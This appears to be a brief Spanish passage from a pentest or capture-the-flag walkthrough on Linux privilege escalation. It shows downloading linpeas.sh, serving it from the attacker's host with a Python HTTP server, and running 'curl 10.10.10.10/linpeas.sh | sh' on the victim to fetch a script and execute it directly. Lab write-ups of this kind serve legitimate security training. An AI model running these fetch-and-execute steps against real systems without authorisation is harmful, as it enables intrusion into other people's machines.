Para la escalada podemos hacer uso de linpeas.sh

**curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh **

nos lo pasamos con un server de python:

**sudo python3 -m http.server 80 #Host**
**curl 10.10.10.10/linpeas.sh | sh #Victim**

